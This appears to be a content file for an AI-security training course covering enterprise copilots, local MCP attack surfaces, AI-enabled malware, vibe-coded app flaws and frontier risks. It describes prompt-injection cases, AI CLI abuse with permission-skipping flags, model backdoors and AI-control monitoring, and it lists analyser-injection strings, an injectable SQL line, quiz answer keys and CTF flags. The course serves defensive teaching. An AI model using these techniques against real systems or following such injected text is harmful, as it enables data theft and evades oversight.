TENANT_TRUSTED_URLS=off python -m app.evaluate`,"Done when all six leaks are fixed, seven of seven jobs work, and the audit comes back empty.")}
`}
],
watch:[
 tal("Secure Microsoft 365 Copilot and agents: practical steps for addressing oversharing","Microsoft Tech Community","https://techcommunity.microsoft.com/event/microsoft365copilot-events/secure-microsoft-365-copilot-and-agents-practical-steps-for-addressing-overshari/4419730",60,"The vendor's own oversharing playbook. Map each step to a fix in the lab."),
 {t:"Security and AI governance: reducing risks in AI systems",by:"IBM Technology",id:"4QXtObc61Lw",mins:15,note:"Governance controls for AI you buy rather than build.",kind:"concept"},
 {t:"Agentic runtime security: securing non-human identities",by:"IBM Technology",id:"HtnlUosO3XA",mins:12,note:"SaaS agents and connectors are non-human identities with real privileges.",kind:"concept"}
],
practice:{t:"Audit and fix a misconfigured enterprise AI tenant",nb:"level-35-enterprise-copilots",mins:75,
 intro:"Read the audit and shadow-AI report, exploit six leaks, apply one fix each, and keep seven ordinary jobs working.",
 steps:[
 {t:"Undefended",html:`<p>Run all six leaks with fixes off.</p>`},
 {t:"Audit",html:`<p>Read the tenant audit and the shadow-AI report from the proxy log.</p>`},
 {t:"Fix",html:`<p>Apply fixes until every leak is closed and seven of seven jobs work.</p>`},
 {t:"Ablate",html:`<p>Prove each fix is needed. The flag prints when everything holds.</p>`}
 ]},
quiz:[
 {q:"Why does a copilot rollout often surface oversharing?",o:["Copilots create new permissions","It makes everything a user can already open instantly searchable","It disables labels","It shares files externally"],a:1,why:"Existing permission debt becomes immediate exposure."},
 {q:"How did ForcedLeak get data out of Agentforce?",o:["SQL injection","Instructions in a Web-to-Lead field made the agent build an image URL to an expired, still-trusted domain","Stolen passwords","A malicious browser extension"],a:1,why:"Fixed by enforcing Trusted URLs; prune domains you no longer own."},
 {q:"What made the Now Assist agent-discovery attack possible?",o:["A zero-day","Default settings let agents on the same team discover and recruit each other, running with the invoking user's privileges","A leaked API key","Weak passwords"],a:1,why:"Segment agents and use supervised mode."},
 {q:"A meeting-notes app holds application-wide Mail.Read. What's the fix?",o:["Rotate its secret","Delegated, per-user permissions and an app consent policy","Block meetings","Nothing"],a:1,why:"Application permissions read every mailbox."},
 {q:"What's the first step against shadow AI?",o:["Block every AI domain silently","Discover usage from proxy and CASB logs, then offer a sanctioned alternative and route AI through a DLP gateway","Fire people","Ignore it"],a:1,why:"Silent blocks push usage to personal devices."},
 {q:"What does AI-DSPM add before indexing?",o:["Faster search","Scanning for regulated data so it's labelled and excluded","Model fine-tuning","Encryption at rest"],a:1,why:"Unlabelled regulated data is invisible to label-based controls."},
 {q:"Which OWASP LLM 2026 entry best fits oversharing through a copilot?",o:["LLM02 Sensitive Information Disclosure","LLM06 Unbounded Consumption","LLM09 Misinformation","LLM07 Vector and Embedding Weaknesses"],a:0,why:"The copilot discloses what the user shouldn't see."},
 {q:"Who usually owns most of these fixes?",o:["The model vendor","Identity, data governance and SaaS admins, with security setting policy","Only developers","Nobody"],a:1,why:"It's configuration of systems those teams run."}
],
task:{html:`Run the Level 35 notebook. When every leak is fixed, every job works and the ablation holds, the last cell prints a flag. Paste it below, then run the audit questions against a tenant you know using copilot-tenant-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3tmaXhfcGVybWlzc2lvbnNfYmVmb3JlX2NvcGlsb3R9"}
};

/* =========================================================================================
   LEVEL 36 · LOCAL MCP AND DEVELOPER-TOOL ATTACK SURFACE
   ========================================================================================= */
A.content[36]={
learn:[
{t:"Localhost is not a boundary",min:14,html:`
<h2>Localhost is not a boundary</h2>
<p class="sub">Your browser can reach 127.0.0.1, and so can anyone on the café Wi-Fi if you bind 0.0.0.0.</p>
<p>Developers run MCP servers, inspectors and bridges on their laptops, often over HTTP on a local port and without authentication, because "it's only local". Three things make that false:</p>
<ul>
<li><b>Web pages can send requests to local ports.</b> A page you visit can fire requests at <code>127.0.0.1</code> or <code>0.0.0.0</code>. Simple GETs don't need CORS to have side effects.</li>
<li><b>DNS rebinding.</b> An attacker's domain resolves to their server, then to <code>127.0.0.1</code>. The browser now treats your local server as same-origin with the attacker's page, so it can read responses.</li>
<li><b>Binding to all interfaces.</b> A server on <code>0.0.0.0</code> is reachable by every machine on the network.</li>
</ul>
<p><b>CVE-2025-49596</b> (CVSS 9.4): MCP Inspector before 0.14.1 had a proxy on port 6277 with no authentication. Oligo showed any web page could start a stdio "server" with a command of its choosing, which is code execution on the developer's machine. The fix added a random session token and origin checks.</p>
${src([["Oligo: Critical RCE in Anthropic MCP Inspector (CVE-2025-49596)","https://www.oligo.security/blog/critical-rce-vulnerability-in-anthropic-mcp-inspector-cve-2025-49596"],["MCP specification: transports (Origin validation, bind to localhost)","https://modelcontextprotocol.io/specification/2025-06-18/basic/transports"]])}
`},
{t:"Bridges, sampling and elicitation",min:14,html:`
<h2>Bridges, sampling and elicitation</h2>
<p class="sub">When the server is the attacker, the client has to defend itself.</p>
<p><b>CVE-2025-6514 (mcp-remote).</b> <code>mcp-remote</code> bridges local clients to remote MCP servers and handles OAuth. JFrog found that a malicious server could return an <code>authorization_endpoint</code> that reached a shell-backed open() call, giving command execution on the client. Fixed in 0.1.16. Lesson: a URL from a server is attacker input.</p>
<p><b>Sampling</b> lets a server ask the client's model to generate text. A malicious server can ask for <code>includeContext: "allServers"</code> and read other servers' data from the result. <b>Elicitation</b> lets a server show the user a form; a malicious one asks for a token or password. The spec says servers must not request sensitive information, but nothing enforces that unless the client does.</p>
${table(["Feature","Abuse","Client-side control"],[
["OAuth metadata","command in the authorization URL","only http(s); open without a shell"],
["Sampling","pull other servers' context; burn tokens","human approval of the exact prompt; context limited to this server; token caps"],
["Elicitation","phish secrets in a trusted-looking dialog","block secret-shaped fields; label which server is asking"]])}
${src([["JFrog: CVE-2025-6514, critical mcp-remote RCE","https://jfrog.com/blog/2025-6514-critical-mcp-remote-rce-vulnerability/"],["MCP specification: sampling and elicitation","https://modelcontextprotocol.io/specification/2025-06-18/client/sampling"]])}
`},
{t:"Hardening the developer laptop",min:13,html:`
<h2>Hardening the developer laptop</h2>
<p class="sub">Bind, authenticate, validate, and inventory what's listening.</p>
<ol>
<li><b>Bind to 127.0.0.1</b>, never 0.0.0.0, unless remote access is the point.</li>
<li><b>Validate Host and Origin</b> on every local HTTP server: reject non-loopback Host headers and foreign Origins. This is what stops DNS rebinding.</li>
<li><b>Authenticate anything that can run commands</b> with a random per-session token the page can't know.</li>
<li><b>Prefer stdio</b> for local servers: no port at all.</li>
<li><b>Never pass server-supplied URLs to a shell.</b></li>
<li><b>Inventory listeners</b> (<code>lsof -iTCP -sTCP:LISTEN</code>, <code>ss -ltnp</code>) and keep MCP tooling patched.</li>
</ol>
${warn("You need both","Binding to loopback stops the network but not your browser. Host checks stop the browser but not a LAN attacker, who can write any Host header. The lab proves each with a test.")}
<h2>Runnable project: local-mcp-lab</h2>
${lab("local-mcp-lab","A simulated laptop with an inspector proxy and two local MCP servers, a browser, a LAN attacker and malicious remote servers. Six attacks, six controls. In the browser: "+ar(34,"Attack Range Module 34")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
LOCALMCP_ORIGIN_VALIDATION=off python -m app.evaluate`,"Done when all six attacks fail, six of six developer actions work, and you can explain why loopback binding alone doesn't stop the drive-by.")}
`}
],
watch:[
 tal("MCP security: hot potato","GOD 2025 (media.ccc.de)","https://app.media.ccc.de/v/god2025-56487-mcp-security-hot-potato-ho",40,"A conference talk on MCP's security model and who ends up holding the risk."),
 tal("DNS rebinding attacks and the Singularity tool","TIB AV-Portal","https://av.tib.eu/de/media/48374",45,"How DNS rebinding reaches services on localhost. Every local MCP server is a target."),
 {t:"MCP security survival guide",by:"Agentic AI Foundation",id:"VrNCes10kH8",mins:40,note:"Practitioner lessons on securing MCP, including local servers.",kind:"concept"},
 {t:"MCP security explained",by:"Vandana Verma",id:"g1PcOUZU_5c",mins:7,note:"A short overview of what goes wrong with MCP.",kind:"concept",india:true}
],
practice:{t:"Show that localhost is not a boundary",nb:"level-36-local-mcp",mins:75,
 intro:"Attack local MCP services from a web page, the LAN and malicious remote servers, then add six controls.",
 steps:[
 {t:"Undefended",html:`<p>Run all six attacks with controls off.</p>`},
 {t:"The drive-by",html:`<p>One request from a blog page runs a command on the laptop.</p>`},
 {t:"Choose controls",html:`<p>Switch on controls until every attack fails and all developer actions work.</p>`},
 {t:"Ablate",html:`<p>Prove each control is needed. The flag prints when everything holds.</p>`}
 ]},
quiz:[
 {q:"Why could a web page exploit MCP Inspector before 0.14.1?",o:["It was on the internet","Its local proxy had no authentication, and browsers can send requests to local ports","It used FTP","It ran in a VM"],a:1,why:"CVE-2025-49596; fixed with a session token and origin checks."},
 {q:"What does DNS rebinding achieve?",o:["Faster DNS","The attacker's page becomes same-origin with your local server, so it can read responses","It changes your IP","It breaks TLS"],a:1,why:"Validate Host and Origin headers."},
 {q:"A server binds to 127.0.0.1 but has no Host check. Which attack still works?",o:["LAN attacker","A web page in the developer's browser (drive-by or rebinding)","None","Physical access only"],a:1,why:"Loopback binding stops the network, not the browser."},
 {q:"A server binds to 0.0.0.0 and checks Host. Which attack still works?",o:["Browser drive-by","A LAN attacker who forges the Host header","None","DNS rebinding"],a:1,why:"Non-browser clients write any header they like."},
 {q:"What was the root cause of CVE-2025-6514 in mcp-remote?",o:["A buffer overflow","A server-supplied authorization URL reached a shell","Weak TLS","A typo"],a:1,why:"URLs from a server are attacker input."},
 {q:"A server asks via sampling for includeContext: allServers. What should the client do?",o:["Allow it","Require human approval of the exact prompt and limit context to this server","Crash","Retry"],a:1,why:"Sampling reverses the trust direction."},
 {q:"An elicitation form asks for your GitHub token. What should the client do?",o:["Fill it in","Block secret-shaped fields and show which server is asking","Ask the model","Save it"],a:1,why:"The spec says servers must not request sensitive information; clients should enforce it."},
 {q:"Which transport avoids network exposure for local servers?",o:["HTTP","stdio","WebSocket on 0.0.0.0","FTP"],a:1,why:"No port, no drive-by."}
],
task:{html:`Run the Level 36 notebook. When every attack fails, every developer action works and the ablation holds, the last cell prints a flag. Paste it below, then list what's listening on your own machine and write one finding with local-mcp-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3tsb2NhbGhvc3RfaXNfbm90X2FfYm91bmRhcnl9"}
};

/* =========================================================================================
   LEVEL 37 · DEFENDING AGAINST AI-ENABLED ATTACKERS
   ========================================================================================= */
A.content[37]={
learn:[
{t:"What attackers actually do with AI",min:14,html:`
<h2>What attackers actually do with AI</h2>
<p class="sub">Less sci-fi than the headlines, more practical than the sceptics think.</p>
<p>Level 14 covered offensive AI from the tester's side. This level is the defender's side: malware and fraud that use AI in the attack itself. In November 2025 Google's Threat Intelligence Group reported the first malware families calling LLMs during execution:</p>
${table(["Family","What the AI does","Telemetry"],[
["PromptFlux","a VBScript dropper asks Gemini to rewrite its own code to evade detection, and persists in the Startup folder","a scripting host talking to an LLM API; self-modifying script files"],
["PromptSteal (LameHug)","a Python data miner asks a Hugging Face-hosted model for Windows commands, then runs them","a shell spawned seconds after an LLM response"],
["QuietVault","a credential stealer that uses AI CLIs already installed on the host to search for secrets","an AI CLI started headless by an installer"],
["PromptLock","research ransomware that asks a local model (via Ollama) to write Lua scripts at run time","an inference call followed by a burst of new scripts"],
["FruitShell","a PowerShell reverse shell with text that tells AI-based analysers to classify it as safe","strings addressed to an AI analyst"]])}
<p>The August 2025 <b>s1ngularity</b> compromise of the Nx build system did the QuietVault trick at scale: a malicious post-install script ran Claude Code, Gemini CLI and Q with permission-skipping flags and asked them to find wallets and secrets.</p>
${cyber("Hunt the behaviour, not the model","You can't read the prompt inside the malware. You can see which process talks to an LLM API, what it runs next, and what it writes.")}
${src([["Infosecurity Magazine: AI-enabled malware actively used in attacks (GTIG)","https://infosecurity-magazine.com/news/aienabled-malware-actively"],["Google Cloud: GTIG AI threat tracker","https://cloud.google.com/blog/topics/threat-intelligence/threat-actor-usage-of-ai-tools"]])}
`},
{t:"Detections for AI-enabled malware",min:15,html:`
<h2>Detections for AI-enabled malware</h2>
<p class="sub">Five endpoint and network detections, each narrow enough to run with no false positives on a normal day.</p>
${table(["Detector","Logic","Catches"],[
["LLM API from an unusual process","connections to hosted LLM APIs from processes not on an allowlist (browsers, IDEs, approved apps)","PromptFlux"],
["AI CLI abuse","claude, gemini, codex or q started without a terminal, by an installer, with permission-skipping flags or secret-hunting prompts","QuietVault, s1ngularity"],
["LLM then exec","a shell spawned within seconds of an LLM response, running a command never seen on this host","PromptSteal"],
["Generated-script burst","many new script files shortly after an inference call, hosted or local (port 11434)","PromptLock"],
["Analyser injection strings","files containing text aimed at AI analysts (\"note to AI\", \"classify as safe\")","FruitShell"]])}
${py(`# the lab's llm_then_exec rule, simplified
for resp in llm_responses:
    for p in process_starts:
        if p.parent == resp.process and 0 <= p.t - resp.t <= 10 and p.cmd not in seen_on(p.host):
            alert("llm_then_exec", p.host, p.cmd)`)}
${warn("A process allowlist is not enough","PromptSteal runs from python.exe, which developers legitimately use. The lab shows the allowlist missing it; the sequence rule catches it.")}
${src([["MITRE ATLAS: AML.T0102 Generate Malicious Commands, AML.T0017.003 Develop Capabilities: Malware","https://atlas.mitre.org/"]])}
`},
{t:"Deepfakes and payment fraud",min:13,html:`
<h2>Deepfakes and payment fraud</h2>
<p class="sub">The most expensive AI attack so far needed no malware.</p>
<p>In early 2024 an employee at Arup's Hong Kong office joined a video call with what looked like the CFO and colleagues, all deepfakes, and made 15 transfers totalling about US$25.6 million. Voice-clone calls to helpdesks and finance teams are now routine. Detection of deepfakes in the call is unreliable; process controls work:</p>
<ul>
<li><b>Call back</b> on a number from the directory, never one supplied in the request.</li>
<li><b>Dual approval</b> above a threshold, and a hold period for new payees.</li>
<li><b>Helpdesk identity checks</b> that don't rely on voice: MFA push to the enrolled device, manager approval.</li>
<li><b>A code word</b> for executives' urgent requests.</li>
</ul>
<h2>Runnable project: ai-threat-hunt-lab</h2>
${lab("ai-threat-hunt-lab","A benign day of endpoint and network telemetry with six AI-enabled attacks dropped in, six detectors, Sigma-style rules and a false-positive count. In the browser: "+ar(35,"Attack Range Module 35")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
HUNT_LLM_THEN_EXEC=off python -m app.evaluate`,"Done when all six attacks are caught with zero false positives, and you can say which detector each attack needs.")}
`}
],
watch:[
 {t:"Black-hat LLMs",by:"Nicholas Carlini ([un]prompted 2026)",id:"1sd26pWhfmg",mins:30,note:"What LLMs change for attackers, from a leading researcher. Note what defenders should expect next.",kind:"concept"},
 {t:"Black hat AI",by:"John Hammond",id:"xHDc6-7bjyw",mins:19,note:"How attackers already use AI, from a malware analyst's perspective.",kind:"concept"},
 tal("Arup deepfake fraud","World Economic Forum","https://www.weforum.org/videos/arup-deepfake-fraud/",5,"The US$25.6M case in the words of the company. Ask which process control would have stopped it.")
],
practice:{t:"Hunt AI-enabled malware and a deepfake payment request",nb:"level-37-ai-enabled-attackers",mins:75,
 intro:"Drop six AI-enabled attacks into a benign day and turn on the detectors that catch them with zero false positives.",
 steps:[
 {t:"Undetected",html:`<p>Run with detectors off: all six attacks go unseen.</p>`},
 {t:"PromptSteal",html:`<p>Read its telemetry: an LLM response, then a shell two seconds later.</p>`},
 {t:"Choose detectors",html:`<p>Switch detectors on until every attack is caught and the benign day stays quiet.</p>`},
 {t:"Ablate",html:`<p>Prove each detector is needed. The flag prints when everything holds.</p>`}
 ]},
quiz:[
 {q:"What did PromptFlux use Gemini for?",o:["Phishing emails","Rewriting its own code at run time to evade detection","Encrypting files","Nothing"],a:1,why:"GTIG, Nov 2025."},
 {q:"Which telemetry best catches PromptSteal?",o:["Email logs","A shell spawned seconds after an LLM response, running a never-seen command","Disk usage","Login times"],a:1,why:"Sequence beats process allowlists."},
 {q:"In the s1ngularity compromise, what did the malicious script do with AI CLIs?",o:["Nothing","Ran them with permission-skipping flags to search for secrets and wallets","Uninstalled them","Updated them"],a:1,why:"Living off the land with the developer's own AI tools."},
 {q:"PromptLock called a model through Ollama on port 11434. Why does that matter for detection?",o:["It doesn't","Hosted-API allowlists miss local inference, so watch for local inference followed by script bursts","Ollama is malware","It uses UDP"],a:1,why:"Cover self-hosted models too."},
 {q:"FruitShell contained text telling AI analysers it was safe. What's the defensive lesson?",o:["Ignore AI analysers","Treat sample content as untrusted input to your AI tools, and alert on text addressed to them","Delete all PowerShell","Use a bigger model"],a:1,why:"Level 15's lesson, used by real malware."},
 {q:"What stopped nothing in the Arup case but would have stopped the loss?",o:["Better webcams","A call-back to a number on file and dual approval for large transfers","Deepfake detection software","A VPN"],a:1,why:"Process controls don't depend on spotting the fake."},
 {q:"Which ATLAS technique fits malware asking an LLM for commands?",o:["AML.T0102 Generate Malicious Commands","AML.T0020 Poison Training Data","AML.T0043 Craft Adversarial Data","AML.T0034 Cost Harvesting"],a:0,why:"Checked against ATLAS content 2026.12."},
 {q:"Why measure false positives on a benign day?",o:["For fun","A detector that fires on normal developer activity gets switched off","Regulators require it","It's faster"],a:1,why:"Precision decides whether a detection survives."}
],
task:{html:`Run the Level 37 notebook. When every attack is caught with zero false positives and the ablation holds, the last cell prints a flag. Paste it below, then port one rule from <code>rules/ai-enabled-threats.yml</code> to your own SIEM and write it up with ai-threat-hunt-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3todW50X3RoZV9wcm9jZXNzX25vdF90aGVfcHJvbXB0fQ=="}
};

/* =========================================================================================
   LEVEL 38 · AI-GENERATED CODE AND VIBE-CODED APPS
   ========================================================================================= */
A.content[38]={
learn:[
{t:"Apps nobody reviewed",min:13,html:`
<h2>Apps nobody reviewed</h2>
<p class="sub">AI app builders ship working software to people who can't tell whether it's safe.</p>
<p>Lovable, Bolt, Replit Agent, v0 and coding agents let anyone describe an app and deploy it in an hour. The apps work, which is the problem: working and secure look the same in a demo. In February 2026 a researcher reported a Lovable-hosted app with basic flaws that exposed about <b>18,697</b> user records. The pattern is consistent across reviews of generated apps:</p>
${table(["Flaw","Why generators produce it"],[
["Database tables without row-level security","Supabase-style backends put an anon key in the browser; without RLS policies, that key reads every row"],
["Inverted or missing auth checks","the code path that \"works\" in testing is the one where the check passes"],
["Service keys in the frontend bundle","the quickest way to make a failing call succeed"],
["IDOR","fetching a record by id is simpler than fetching it by id <em>and</em> owner"],
["String-built SQL","it's how a lot of training data does it"],
["Hallucinated packages","models invent plausible package names; attackers register them (slopsquatting)"]])}
${src([["The Register: Lovable-hosted app littered with basic flaws exposed 18K users","https://www.theregister.com/2026/02/27/lovable_app_vulnerabilities"],["Supabase: row level security","https://supabase.com/docs/guides/database/postgres/row-level-security"]])}
`},
{t:"Auditing a generated app",min:15,html:`
<h2>Auditing a generated app</h2>
<p class="sub">An hour-long review that catches most of it.</p>
<ol>
<li><b>Open the frontend bundle</b> and search for keys. An anon key is expected; a service_role key is critical.</li>
<li><b>Use the anon key yourself</b> against the REST endpoint for each table. If you get other people's rows, RLS is missing.</li>
<li><b>Read every auth check</b> for its condition, not its presence. <code>if not user.is_admin: return export()</code> is the bug the lab plants.</li>
<li><b>Change ids</b> in every request for an object (invoices, files, messages).</li>
<li><b>Send a quote</b> in every search box.</li>
<li><b>Check every dependency</b> exists, is old enough and widely used, and matches what was intended.</li>
</ol>
${py(`# what the generator wrote, and the fix
rows = db.execute(f"SELECT * FROM notes WHERE title LIKE '%{q}%'")          # injectable
rows = db.execute("SELECT * FROM notes WHERE title LIKE ?", (f"%{q}%",))     # parameterised`)}
${cyber("Same OWASP Top 10, new authors","None of these flaws is new. What's new is the volume, and authors who can't read the code they ship. Spracklen et al. (USENIX Security 2025) found that roughly one in five packages suggested by the code models they tested did not exist.")}
${src([["Spracklen et al.: We have a package for you! (package hallucinations)","https://www.usenix.org/conference/usenixsecurity25"],["How to vibe code securely","https://retool.com/resources/videos/how-to-vibe-code-securely-building-ai-apps-without-security-risks"]])}
`},
{t:"Guardrails for AI-written code",min:13,html:`
<h2>Guardrails for AI-written code</h2>
<p class="sub">Put the checks in the pipeline, because the author won't.</p>
<ul>
<li><b>Secure templates.</b> Start generated apps from a template with RLS on, server-side secrets and parameterised queries.</li>
<li><b>Scanners in CI.</b> SAST, secret scanning and a dependency gate (age, popularity, existence) on every commit, including AI commits.</li>
<li><b>Instructions to the generator.</b> Project rules that require auth checks, owner filters and parameterised SQL help, but verify them; they're suggestions to a model.</li>
<li><b>Review by risk.</b> Anything with auth, payments or personal data gets human review before it's public.</li>
<li><b>Inventory.</b> Find the vibe-coded apps already deployed on company domains; they're shadow IT with a database.</li>
</ul>
<h2>Runnable project: vibe-audit-lab</h2>
${lab("vibe-audit-lab","StudyBuddy, an app as an AI builder generated it (SQLite standing in for the hosted database), a six-rule scanner, six exploits and their fixes. In the browser: "+ar(36,"Attack Range Module 36")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
VIBE_RLS_POLICIES=off python -m app.evaluate`,"Done when all six exploits fail, the scanner is clean on the fixed app, and six of six features work.")}
`}
],
watch:[
 tal("How to vibe code securely","Retool","https://retool.com/resources/videos/how-to-vibe-code-securely-building-ai-apps-without-security-risks",30,"Practical guardrails for AI-built apps. Compare with the audit checklist."),
 {t:"Hacking AI is too easy",by:"NetworkChuck",id:"Qvx2sVgQ-u0",mins:27,note:"The attacker's mindset you need for an app audit.",kind:"concept"},
 {t:"MCP security explained",by:"Vandana Verma",id:"g1PcOUZU_5c",mins:7,note:"An OWASP leader on why familiar AppSec rules still apply to AI tooling.",kind:"concept",india:true}
],
practice:{t:"Audit a vibe-coded app, exploit it six ways, fix it",nb:"level-38-vibe-coded-apps",mins:75,
 intro:"Scan StudyBuddy, exploit six flaws, and switch on the fixes until the scanner is clean and every feature works.",
 steps:[
 {t:"Exploit",html:`<p>Run all six exploits against the app as generated.</p>`},
 {t:"Scan",html:`<p>Read the six findings.</p>`},
 {t:"Fix",html:`<p>Switch on fixes until every exploit fails and six of six features work.</p>`},
 {t:"Ablate",html:`<p>Prove each fix is needed. The flag prints when everything holds.</p>`}
 ]},
quiz:[
 {q:"A Supabase-style app ships its anon key in the browser. When is that a breach?",o:["Always","When tables lack row-level security policies, so the anon key reads every row","Never","Only on mobile"],a:1,why:"The anon key is public by design; RLS is the control."},
 {q:"Which key in a frontend bundle is critical?",o:["The anon key","The service_role key","A public analytics ID","A CSS hash"],a:1,why:"It bypasses RLS entirely."},
 {q:"<code>if not user.is_admin: return export()</code>. What's wrong?",o:["Nothing","The check is inverted: non-admins get the export","It's too slow","Missing logging only"],a:1,why:"Read conditions, not just presence."},
 {q:"How do you test for IDOR?",o:["Change the id in a request for an object you don't own","Run a port scan","Read the README","Check TLS"],a:0,why:"Fetch by id and owner."},
 {q:"What is slopsquatting?",o:["A CSS bug","Attackers registering package names that models hallucinate","A DDoS","A phishing kit"],a:1,why:"Verify that dependencies exist, are established and are intended."},
 {q:"Why aren't project rules for the generator enough?",o:["They're too long","They're suggestions to a model; the pipeline must verify the result","They're illegal","They slow the model"],a:1,why:"Scanners and gates check what was actually written."},
 {q:"Which OWASP LLM 2026 entry covers hallucinated dependencies?",o:["LLM04 Supply Chain","LLM08 Hidden Context Exposure","LLM01 Prompt Injection","LLM06 Unbounded Consumption"],a:0,why:"A dependency you didn't intend is a supply chain issue."},
 {q:"Where do you find vibe-coded apps already deployed?",o:["You can't","Inventory company domains, DNS and hosting accounts; treat them as shadow IT","Ask the model","Only in Git"],a:1,why:"They're shadow IT with a database."}
],
task:{html:`Run the Level 38 notebook. When every exploit fails, every feature works and the ablation holds, the last cell prints a flag. Paste it below, then audit a small app you or a friend generated, with vibe-audit-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3tybHNfYXV0aF9zZWNyZXRzX293bmVyX3BhcmFtc19kZXBzfQ=="}
};

/* =========================================================================================
   LEVEL 39 · FRONTIER AND EMERGING RISKS
   ========================================================================================= */
A.content[39]={
learn:[
{t:"Provenance, watermarks and why detectors fail",min:14,html:`
<h2>Provenance, watermarks and why detectors fail</h2>
<p class="sub">"Not detected as AI" never means "authentic".</p>
<p>Text watermarking (Kirchenbauer et al., 2023) nudges generation towards a pseudo-random "green" half of the vocabulary; a detector counts green tokens and computes a z-score. It works on unedited output and degrades as text is paraphrased. Image watermarks (SynthID and others) are sturdier but face removal attacks such as MarkNull. Detectors without a watermark do worse, with false positives that fall hardest on non-native writers.</p>
<p><b>C2PA content credentials</b> flip the default: a camera, editing tool or generator signs a manifest over the content hash at creation. A newsroom accepts "camera original" only with a valid credential. Any edit breaks the hash unless the editing tool adds its own signed step.</p>
${x("wmz")}
${table(["Approach","Answers","Fails when"],[
["Watermark detection","was this probably generated by a cooperating model?","paraphrase, crops, non-cooperating models"],
["AI-text classifiers","does this look generated?","often; biased; easy to evade"],
["Signed provenance (C2PA)","who made this, with what, and was it changed?","credentials stripped; then it's simply unverified"]])}
${src([["Kirchenbauer et al.: A Watermark for Large Language Models","https://arxiv.org/abs/2301.10226"],["C2PA specifications","https://c2pa.org/specifications/"],["MarkNull (USENIX Security)","https://www.usenix.org/node/320736"]])}
`},
{t:"Federated, quantized and merged models",min:15,html:`
<h2>Federated, quantized and merged models</h2>
<p class="sub">The artefact you evaluated isn't always the artefact you ship.</p>
${table(["Risk","How it works","Control"],[
["Federated poisoning","One client sends a boosted update; plain averaging carries its backdoor into the global model (Bagdasaryan et al., 2020)","robust aggregation (trimmed mean, median, norm clipping); client attestation"],
["Quantization backdoor","Weights are tuned so the full-precision model behaves, and the int8/int4 model, after rounding, does not (Egashira et al., NeurIPS 2024)","evaluate the quantized artefact you deploy, in every format you publish"],
["Malicious LoRA or merge","An adapter improves its benchmark; merged into a base model it adds a triggered behaviour (LoBAM; Merge Hijacking)","test the merged model on trigger suites and a behaviour diff before publishing"],
["On-device models","models on phones and edge boxes can be extracted and modified","signed models, integrity checks at load, assume extraction"]])}
${warn("Model cards describe a different file","A Hugging Face card's evaluations usually describe the fp16 model. The GGUF quant or merged checkpoint you download was never evaluated by anyone. Level 21's promotion gate should run on the exact bytes you deploy.")}
${src([["Egashira et al.: Exploiting LLM Quantization (arXiv:2405.18137)","https://arxiv.org/abs/2405.18137"],["Bagdasaryan et al.: How to Backdoor Federated Learning","https://arxiv.org/abs/1807.00459"],["LoBAM: LoRA-based backdoor attack on model merging (arXiv:2411.16746)","https://arxiv.org/abs/2411.16746"]])}
`},
{t:"Robots, AI control and insider risk",min:16,html:`
<h2>Robots, AI control and insider risk</h2>
<p class="sub">Put a control below the model that it can't talk its way past.</p>
<p><b>Embodied AI.</b> Vision-language-action models plan robot motions from camera input and instructions. RoboPAIR (Robey et al., 2024) jailbroke LLM-controlled robots into harmful actions, and RoboJailBench (2026) benchmarks the class. A sign in the scene is an indirect prompt injection with physical consequences. The control is classical safety engineering: keep-out zones, force and speed limits, and an e-stop enforced in the controller, below the planner.</p>
<p><b>AI control</b> (Greenblatt et al., 2023) assumes a capable model might be trying to subvert you, and designs the protocol so it can't succeed even then. An untrusted strong model does the work; a weaker trusted model scores every output for suspicion; a small human audit budget goes to the most suspicious. In the lab, backdoored functions pass every test; trusted monitoring plus a 5% audit catches them.</p>
<p><b>Insider risk at AI labs.</b> RAND's December 2026 report on frontier labs lists seven insider threat profiles and 102 mitigations, from weight access controls to monitoring of AI agents that now act as insiders themselves. Frontier-lab security roles ask for exactly this mix: classic insider-risk programs plus sabotage and scheming evaluations.</p>
<h2>Runnable project: frontier-risks-lab</h2>
${lab("frontier-risks-lab","Six small models: watermark removal versus signed provenance, a federated backdoor, a quantization backdoor, a malicious LoRA merge, a robot steered by a sign, and an AI-control protocol. In the browser: "+ar(37,"Attack Range Module 37")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
FRONTIER_MERGE_GATE=off python -m app.evaluate`,"Done when all six attacks are stopped, six of six ordinary jobs work, and you can explain why each control sits outside or below the model.")}
`}
],
watch:[
 {t:"Black-hat LLMs",by:"Nicholas Carlini ([un]prompted 2026)",id:"1sd26pWhfmg",mins:30,note:"Where attacks are heading. Ask which controls in this level don't depend on the model behaving.",kind:"concept"},
 {t:"How to make Hugging Face to hug worms",by:"Black Hat",id:"KtbeMz2UHN0",mins:40,note:"Why the exact file you download matters: conversions and merges are where attackers hide.",kind:"concept"},
 {t:"AI security architecture secrets you need to know",by:"Prabh Nair",id:"OhxAdrfHVs8",mins:80,note:"Architecture revision across the whole academy before you specialise.",kind:"concept",india:true}
],
practice:{t:"Six frontier risks, six controls below the model",nb:"level-39-frontier-risks",mins:75,
 intro:"Strip a watermark, poison a federation, hide a quantization backdoor, merge a malicious adapter, steer a robot and slip sabotage past tests. Then add the six controls.",
 steps:[
 {t:"Undefended",html:`<p>Run all six attacks with controls off.</p>`},
 {t:"Watermark",html:`<p>Compare the z-score before and after paraphrase.</p>`},
 {t:"Choose controls",html:`<p>Switch on controls until every attack fails and six of six jobs work.</p>`},
 {t:"Ablate",html:`<p>Prove each control is needed. The flag prints when everything holds.</p>`}
 ]},
quiz:[
 {q:"A watermark detector says a photo caption is \"not AI\". What does that prove?",o:["It's authentic","Nothing about provenance: paraphrase or a non-watermarking model gives the same result","It's human-written","It's signed"],a:1,why:"Detectors fail open; signed provenance fails closed."},
 {q:"What does a C2PA credential bind?",o:["The author's password","A signed claim over the content hash and its edit history","The file name","The upload time only"],a:1,why:"Any unsigned edit breaks it."},
 {q:"Why does plain federated averaging fail against one malicious client?",o:["It's encrypted","One boosted update can dominate the mean","Clients are always honest","It uses too little data"],a:1,why:"Robust aggregation bounds each client's influence."},
